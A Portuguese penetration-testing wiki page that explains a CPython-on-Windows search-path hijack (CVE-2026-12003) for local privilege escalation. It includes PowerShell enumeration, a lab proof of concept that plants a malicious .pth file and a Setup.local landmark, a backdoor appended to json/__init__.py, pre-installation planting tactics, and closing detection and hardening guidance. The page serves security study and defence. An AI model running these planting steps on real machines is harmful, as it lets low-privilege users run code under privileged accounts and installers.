# <span class="translation-source-anchor" id="windows-cpython-build-landmark-and-syspath-hijacking"></span>Sequestro do marco de build e de `sys.path` do CPython no Windows

{{#include ../../../banners/hacktricks-training.md}}

Um ambiente de execução pode manter caminhos relativos destinados apenas à sua árvore de build. Se um ambiente de execução instalado e privilegiado resolver um desses caminhos para um diretório gravável por um usuário com poucos privilégios, um invasor poderá criar o **marco de build** esperado e fazer com que o ambiente confie em um prefixo de biblioteca alternativo. CVE-2026-12003 é um exemplo no CPython para Windows: um `Modules\Setup.local` criado por um invasor pode redirecionar a entrada da biblioteca padrão em `sys.path` sem modificar a instalação protegida do Python.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="cpython-path-construction-chain"></span>Cadeia de construção de caminhos do CPython

Builds do Windows afetados foram compilados com `VPATH=..\..` e o expuseram como `sys._vpath`. O fallback vulnerável em `Modules/getpath.py` tratava `VPATH\Modules\Setup.local` como evidência de que o interpretador estava sendo executado a partir de uma árvore de código-fonte; o fluxo de dados a seguir transforma esse valor de build em um primitivo de caminho de busca em tempo de execução.<sup>[[1]](#references)[[2]](#references)</sup>

| Preparação | Valor derivado para `C:\Program Files\Python314\python.exe` |
| --- | --- |
| Caminho de build compilado | `VPATH=..\..` |
| Marco de build em tempo de execução | `C:\Program Files\Python314\..\..\Modules\Setup.local` |
| Marco criado pelo invasor | `C:\Modules\Setup.local` |
| `build_prefix` selecionado | `C:\` |
| Biblioteca padrão selecionada | `C:\Lib` |
| Resultado | `C:\Lib` controlado pelo invasor é acrescentado a `sys.path` |

A verificação é um fallback usado quando `pybuilddir.txt`, localizado ao lado do executável, está ausente ou não pode ser lido. Isso é importante porque um usuário com poucos privilégios talvez não consiga alterar `C:\Program Files\Python314`, mas ainda possa criar novos diretórios em `C:\`. O processo privilegiado posterior de `python.exe` carrega código Python usando seu próprio token de acesso.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="preconditions"></span>Pré-requisitos

Considere isso uma fronteira de privilégios somente quando todas estas condições forem atendidas:<sup>[[1]](#references)[[2]](#references)</sup>

- O alvo é um build afetado do **CPython para Windows** ; a lógica de caminhos vulnerável não é uma propriedade da linguagem Python.
- O diretório obtido ao resolver `..\..` a partir do diretório que contém `python.exe` permite que um usuário com menos privilégios crie o marco e a árvore `Lib`.
- Mais tarde, um usuário, serviço, instalador ou conta de implantação de software com privilégios mais elevados inicia esse interpretador.
- Nenhuma configuração de isolamento de caminho substitui o caminho de descoberta vulnerável.

## <span class="translation-source-anchor" id="enumeration"></span>Enumeração

Inspecione tanto o valor compilado quanto o caminho de busca efetivo. Um valor `..\..` exposto é uma pista útil, mas não prova que a falha possa ser explorada: resolva também o caminho, teste as ACLs e confirme que um ponto de referência implantado ficaria fora da instalação protegida.<sup>[[1]](#references)[[2]](#references)</sup>

```powershell
python -c "import os,sys; print(sys.executable); print(getattr(sys,'_vpath',None)); print(*sys.path, sep='\n')"

$pythonDir = python -c "import os,sys; print(os.path.dirname(sys.executable))"
$prefix = [IO.Path]::GetFullPath((Join-Path $pythonDir '..\..'))
$prefix
icacls $prefix
```

Não limite a avaliação aos instaladores oficiais. Para cada produto que inclui o `python.exe`, resolva o `sys._vpath` em relação ao diretório real do executável e examine as ACLs dos locais `Modules` e `Lib` resultantes. Um caminho de instalação mais profundo pode ser resolvido para um diretório de aplicativo ou fornecedor diferente, gravável, em vez de `C:\`.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="lab-exploitation-workflow"></span>Fluxo de exploração em laboratório

A PoC de laboratório a seguir reproduz uma parte suficiente do ambiente de execução legítimo abaixo do prefixo selecionado para que o Python seja inicializado, adiciona uma linha executável `.pth` e, por fim, cria o ponto de referência. Crie a carga útil antes do ponto de referência para evitar deixar temporariamente o interpretador apontado para uma árvore de bibliotecas incompleta.<sup>[[1]](#references)</sup>

```powershell
$pythonDir = python -c "import os,sys; print(os.path.dirname(sys.executable))"
$root = [IO.Path]::GetFullPath((Join-Path $pythonDir '..\..'))
robocopy /E "$pythonDir\Lib" "$root\Lib" | Out-Null
robocopy /E "$pythonDir\DLLs" "$root\Lib" | Out-Null
New-Item "$root\Lib\site-packages" -ItemType Directory -Force | Out-Null
'import subprocess;subprocess.run(["cmd.exe","/c","whoami > %TEMP%\\py-landmark.txt"],shell=False)' |
  Set-Content "$root\Lib\site-packages\audit.pth" -Encoding Ascii
New-Item "$root\Modules" -ItemType Directory -Force | Out-Null
New-Item "$root\Modules\Setup.local" -ItemType File -Force | Out-Null
```

Durante a inicialização normal do site, o Python processa arquivos `.pth` nos diretórios site-packages reconhecidos. Somente as linhas que começam com `import` seguido de espaço em branco são executadas, e a instrução executável deve permanecer em uma única linha física; `python -S` suprime a importação automática de `site` e, portanto, esse acionamento.<sup>[[1]](#references)[[4]](#references)</sup>

### <span class="translation-source-anchor" id="import-triggered-alternative"></span>Alternativa acionada por importação

Não é necessário executar código na inicialização. Depois de reproduzir a árvore legítima de bibliotecas, introduza uma porta dos fundos em um módulo que um script privilegiado importe previsivelmente. Por exemplo, adicionar código ao `Lib\json\__init__.py` implantado faz com que ele seja executado quando a vítima importar `json`; escolher um módulo confiável, mas que não seja importado universalmente, pode tornar o acionamento menos perceptível.<sup>[[1]](#references)</sup>

```powershell
'open(r"C:\Windows\Temp\json-import-token.txt","w").write(__import__("subprocess").check_output(["whoami"]).decode())' |
  Add-Content "$root\Lib\json\__init__.py" -Encoding Ascii
```

Essa variante ainda herda o token do processo que faz a importação, mas depende de o aplicativo-alvo importar o módulo modificado. Ao testar software real, preserve o comportamento original do módulo; caso contrário, a importação poderá falhar antes de o fluxo de trabalho privilegiado pretendido ser concluído.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="pre-installation-planting"></span>Implantação antes da instalação

A implantação no caminho de busca pode ocorrer antes da instalação. Um usuário com poucos privilégios pode preparar a futura árvore `Lib` e o arquivo `Modules\Setup.local` e, em seguida, aguardar que um portal de software privilegiado, um fluxo de trabalho do suporte técnico ou um sistema de implantação execute uma instalação para todos os usuários. Instaladores que iniciam o novo interpretador para instalar pacotes ou pré-compilar a biblioteca padrão podem acionar a carga útil com a conta de implantação, sem que um administrador precise abrir o Python manualmente.<sup>[[1]](#references)</sup>

Isso também muda a revisão da implantação: inspecione os diretórios ancestrais graváveis e os diretórios de referência/bibliotecas preexistentes **antes** de instalar ou atualizar um ambiente de execução incluído, em vez de verificar apenas o diretório final de instalação após a implantação.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="detection-and-hardening"></span>Detecção e reforço da segurança

Pontos de investigação úteis no host são o ponto de referência inesperado e a árvore de bibliotecas, seguidos de uma inicialização privilegiada do Python. Procure `Modules\Setup.local`, `Lib\site-packages\*.pth` na raiz ou em locais incomuns, pacotes da biblioteca padrão copiados e arquivos de módulo cujo proprietário ou horário de criação seja diferente do da instalação protegida. Correlacione a criação desses arquivos por um usuário padrão com a execução, por um `python.exe` elevado, de `cmd.exe`, `powershell.exe`, ferramentas de gerenciamento de contas ou outros processos filhos incomuns.<sup>[[1]](#references)</sup>

```powershell
Get-Item C:\Modules\Setup.local -ErrorAction SilentlyContinue | Format-List FullName,CreationTime,LastWriteTime
Get-ChildItem C:\Lib\site-packages -Filter *.pth -ErrorAction SilentlyContinue |
  Select-Object FullName,CreationTime,LastWriteTime
Get-ChildItem C:\Lib -Recurse -File -ErrorAction SilentlyContinue |
  Get-Acl | Where-Object Owner -notmatch 'TrustedInstaller|Administrators|SYSTEM'
```

A correção upstream remove o fallback `VPATH\Modules\Setup.local` e torna `pybuilddir.txt` o único indicador da árvore de compilação. Prefira uma compilação fixa ou uma instalação por usuário gerenciada pelo gerenciador de instalações do Python atual. Quando a atualização for temporariamente impossível, proteja o ancestral resolvido e crie previamente `Modules` com ACLs restritivas; arquivos `._pth` controlados ou `PYTHONHOME` também podem alterar a descoberta, mas exigem testes de compatibilidade da aplicação.<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Bishop Fox - CVE-2026-12003: sequestro do caminho de busca do CPython no Windows e escalonamento de privilégios locais](https://bishopfox.com/blog/python-software-foundation-python-3-11-0a3-to-3-15-0b2)
- [2] [Problema #151544 do CPython - Caminhos de busca dentro da árvore de código podem ser habilitados sem modificar o diretório de instalação](https://github.com/python/cpython/issues/151544)
- [3] [Solicitação de pull #151545 do CPython - Remover a alternativa `VPATH/Modules/Setup.local`](https://github.com/python/cpython/pull/151545)
- [4] [Documentação do Python - arquivos de configuração de caminhos do `site`](https://docs.python.org/3/library/site.html)

{{#include ../../../banners/hacktricks-training.md}}
